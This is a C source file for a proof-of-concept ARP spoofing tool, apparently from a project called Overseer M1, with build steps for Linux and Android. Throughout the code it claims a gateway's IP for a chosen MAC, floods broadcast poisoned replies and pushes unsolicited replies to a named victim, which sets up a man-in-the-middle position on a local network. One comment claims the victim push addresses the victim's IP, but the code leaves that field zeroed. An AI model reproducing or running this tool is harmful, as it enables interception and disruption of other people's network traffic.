/* arp_spoof — Overseer M1 PoC tool.
 *
 * Answers WhoHas(<gw_ip>) with <spoof_mac>, optionally floods broadcast
 * keepalives, and can push a target-unsolicited reply to a specific victim.
 * Self-contained C23, AF_PACKET, no dependencies.
 *
 * Build (host):      cc -std=c23 -Wall -Wextra -O2 tools/poc/arp_spoof.c -o arp_spoof
 * Build (android):   NDK clang --target=aarch64-linux-android21 --sysroot=$NDK/sysroot \
 *                     -D__ANDROID_API__=21 tools/poc/arp_spoof.c -o arp_spoof_arm64
 *
 * Usage:
 *   arp_spoof <iface> <gw_ip> [-m spoof_mac] [-u] [-k ms] [-t victim_ip]
 *     -m mac      MAC to claim for gw_ip (default: iface MAC)
 *     -u          unicast-only: answer requesters, no broadcast keepalive
 *     -k ms       keepalive interval in ms (default 1000)
 *     -t ip       victim IP to push-ARP to (MAC read from /proc/net/arp)
 *
 * Stop: SIGTERM/SIGINT.
 */
#define _DEFAULT_SOURCE

#include <arpa/inet.h>
#include <errno.h>
#include <net/if.h>
#include <net/ethernet.h>
#include <linux/if_packet.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <time.h>
#include <unistd.h>

#define ETH_HDR_LEN 14
#define ARP_HDR_LEN 28
#define BUF_LEN (ETH_HDR_LEN + ARP_HDR_LEN + 16)

struct arp_msg {
  uint16_t hw;      /* 1 = Ethernet */
  uint16_t proto;   /* 0x0800 = IPv4 */
  uint8_t hwlen;    /* 6 */
  uint8_t protolen; /* 4 */
  uint16_t op;      /* 1 = request, 2 = reply */
  uint8_t sha[6];
  uint32_t spa;
  uint8_t tha[6];
  uint32_t tpa;
};

static volatile sig_atomic_t g_stop = 0;

static void on_sig(int s) { (void)s; g_stop = 1; }

static void parse_mac(const char *s, uint8_t out[6])
{
  unsigned int v[6];
  if (sscanf(s, "%x:%x:%x:%x:%x:%x", &v[0], &v[1], &v[2], &v[3], &v[4],
             &v[5]) != 6) {
    fprintf(stderr, "arp_spoof: bad MAC '%s'\n", s);
    exit(1);
  }
  for (int i = 0; i < 6; i++)
    out[i] = (uint8_t)v[i];
}

static void print_mac(const uint8_t m[6])
{
  for (int i = 0; i < 6; i++)
    printf("%02x%s", m[i], i < 5 ? ":" : "");
}

static uint32_t parse_ip(const char *s)
{
  uint32_t v;
  if (inet_pton(AF_INET, s, &v) != 1) {
    fprintf(stderr, "arp_spoof: bad IP '%s'\n", s);
    exit(1);
  }
  return v;
}

static long now_ms(void)
{
  struct timespec ts;
  clock_gettime(CLOCK_MONOTONIC, &ts);
  return (long)ts.tv_sec * 1000L + ts.tv_nsec / 1000000L;
}

/* Read MAC for an IP from /proc/net/arp (kernel ARP cache). 0 on miss. */
static int read_neigh(uint32_t ip, uint8_t out[6])
{
  char ipstr[32];
  inet_ntop(AF_INET, &ip, ipstr, sizeof(ipstr));
  FILE *f = fopen("/proc/net/arp", "r");
  if (!f)
    return 0;
  int found = 0;
  char line[256];
  fgets(line, sizeof(line), f); /* header */
  while (fgets(line, sizeof(line), f)) {
    char laddr[32] = {0};
    char mac[32] = {0};
    unsigned int flags = 0;
    if (sscanf(line, "%31s %x %31s", laddr, &flags, mac) == 3 &&
        flags == 2 /* ARPCACHE_avail */ && strcmp(laddr, ipstr) == 0) {
      parse_mac(mac, out);
      found = 1;
      break;
    }
  }
  fclose(f);
  return found;
}

int main(int argc, char **argv)
{
  if (argc < 3) {
    fprintf(stderr,
            "usage: %s <iface> <gw_ip> [-m spoof_mac] [-u] [-k ms] "
            "[-t victim_ip]\n",
            argv[0]);
    return 1;
  }
  const char *ifname = argv[1];
  uint32_t gw_ip = parse_ip(argv[2]);
  uint8_t spoof_mac[6] = {0};
  int mac_set = 0;
  int unicast_only = 0;
  long keepalive_ms = 1000;
  uint32_t victim_ip = 0;

  for (int i = 3; i < argc; i++) {
    if (!strcmp(argv[i], "-m") && i + 1 < argc) {
      parse_mac(argv[++i], spoof_mac);
      mac_set = 1;
    } else if (!strcmp(argv[i], "-u")) {
      unicast_only = 1;
    } else if (!strcmp(argv[i], "-k") && i + 1 < argc) {
      keepalive_ms = atol(argv[++i]);
    } else if (!strcmp(argv[i], "-t") && i + 1 < argc) {
      victim_ip = parse_ip(argv[++i]);
    } else {
      fprintf(stderr, "arp_spoof: unknown arg '%s'\n", argv[i]);
      return 1;
    }
  }
  if (keepalive_ms < 100)
    keepalive_ms = 100;

  int ifidx = if_nametoindex(ifname);
  if (ifidx <= 0) {
    fprintf(stderr, "arp_spoof: no interface '%s'\n", ifname);
    return 1;
  }

  if (!mac_set) { /* default: claim our own MAC */
    int cfd = socket(AF_INET, SOCK_DGRAM, 0);
    struct ifreq ifr;
    memset(&ifr, 0, sizeof(ifr));
    strncpy(ifr.ifr_name, ifname, IFNAMSIZ - 1);
    if (ioctl(cfd, SIOCGIFHWADDR, &ifr) < 0) {
      perror("arp_spoof: SIOCGIFHWADDR");
      return 1;
    }
    memcpy(spoof_mac, ifr.ifr_hwaddr.sa_data, 6);
    close(cfd);
  }

  int fd = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ARP));
  if (fd < 0) {
    perror("arp_spoof: socket");
    return 1;
  }
  struct sockaddr_ll ll;
  memset(&ll, 0, sizeof(ll));
  ll.sll_family = AF_PACKET;
  ll.sll_ifindex = (unsigned)ifidx;
  ll.sll_protocol = htons(ETH_P_ARP);
  if (bind(fd, (void *)&ll, sizeof(ll)) < 0) {
    perror("arp_spoof: bind");
    return 1;
  }
  struct timeval tv = { .tv_sec = 0, .tv_usec = 20000 };
  setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));

  signal(SIGINT, on_sig);
  signal(SIGTERM, on_sig);

  printf("arp_spoof: iface=%s gw=", ifname);
  {
    char gws[32];
    inet_ntop(AF_INET, &gw_ip, gws, sizeof(gws));
    printf("%s spoof_mac=", gws);
  }
  print_mac(spoof_mac);
  printf(" mode=%s keepalive=%ldms victim=%s\n", unicast_only ? "unicast" : "broadcast",
         keepalive_ms, victim_ip ? "set" : "none");

  char buf[BUF_LEN];
  long last_ka = now_ms();
  long last_stats = now_ms();
  unsigned long req_seen = 0, replies = 0, keepalives = 0, pushes = 0;

  for (;;) {
    if (g_stop)
      break;
    ssize_t n = recv(fd, buf, sizeof(buf), 0);
    if (n > 0) {
      uint8_t *eth = (uint8_t *)buf;
      uint16_t ether_type = ((uint16_t)eth[12] << 8) | eth[13];
      if (n >= (ssize_t)(ETH_HDR_LEN + ARP_HDR_LEN) && ether_type == ETH_P_ARP) {
        const struct arp_msg *a = (const struct arp_msg *)(eth + ETH_HDR_LEN);
        if (ntohs(a->op) == 1 && a->tpa == gw_ip) {
          req_seen++;
          /* Reply to the requester (both modes). */
          uint8_t out[BUF_LEN];
          uint8_t *o = out;
          if (unicast_only)
            memcpy(o, a->sha, 6);
          else
            memset(o, 0xff, 6);
          memcpy(o + 6, spoof_mac, 6);
          o[12] = 0x08;
          o[13] = 0x06;
          struct arp_msg *r = (struct arp_msg *)(o + ETH_HDR_LEN);
          memset(r, 0, sizeof(*r));
          r->hw = htons(1);
          r->proto = htons(0x0800);
          r->hwlen = 6;
          r->protolen = 4;
          r->op = htons(2);
          memcpy(r->sha, spoof_mac, 6);
          r->spa = gw_ip;
          if (unicast_only) {
            memcpy(r->tha, a->sha, 6);
            r->tpa = a->spa;
          }
          sendto(fd, out, ETH_HDR_LEN + ARP_HDR_LEN, 0, (void *)&ll, sizeof(ll));
          replies++;
        }
      }
    }

    long t = now_ms();
    if (t - last_ka >= keepalive_ms) {
      last_ka = t;
      if (!unicast_only) {
        uint8_t out[BUF_LEN];
        uint8_t *o = out;
        memset(o, 0xff, 6);
        memcpy(o + 6, spoof_mac, 6);
        o[12] = 0x08;
        o[13] = 0x06;
        struct arp_msg *r = (struct arp_msg *)(o + ETH_HDR_LEN);
        memset(r, 0, sizeof(*r));
        r->hw = htons(1);
        r->proto = htons(0x0800);
        r->hwlen = 6;
        r->protolen = 4;
        r->op = htons(2);
        memcpy(r->sha, spoof_mac, 6);
        r->spa = gw_ip;
        sendto(fd, out, ETH_HDR_LEN + ARP_HDR_LEN, 0, (void *)&ll, sizeof(ll));
        keepalives++;
      }
      if (victim_ip) {
        uint8_t vmac[6];
        if (read_neigh(victim_ip, vmac)) {
          uint8_t out[BUF_LEN];
          uint8_t *o = out;
          memcpy(o, vmac, 6);
          memcpy(o + 6, spoof_mac, 6);
          o[12] = 0x08;
          o[13] = 0x06;
          struct arp_msg *r = (struct arp_msg *)(o + ETH_HDR_LEN);
          memset(r, 0, sizeof(*r));
          r->hw = htons(1);
          r->proto = htons(0x0800);
          r->hwlen = 6;
          r->protolen = 4;
          r->op = htons(2);
          memcpy(r->sha, spoof_mac, 6);
          r->spa = gw_ip;
          /* target-unsolicited: tpa = victim, tha zero */
          sendto(fd, out, ETH_HDR_LEN + ARP_HDR_LEN, 0, (void *)&ll, sizeof(ll));
          pushes++;
        }
      }
    }

    if (t - last_stats >= 5000) {
      last_stats = t;
      printf("arp_spoof: who-has=%lu replies=%lu keepalives=%lu pushes=%lu\n",
             req_seen, replies, keepalives, pushes);
      fflush(stdout);
    }
  }

  close(fd);
  printf("arp_spoof: stopped (who-has=%lu replies=%lu keepalives=%lu pushes=%lu)\n",
         req_seen, replies, keepalives, pushes);
  return 0;
}
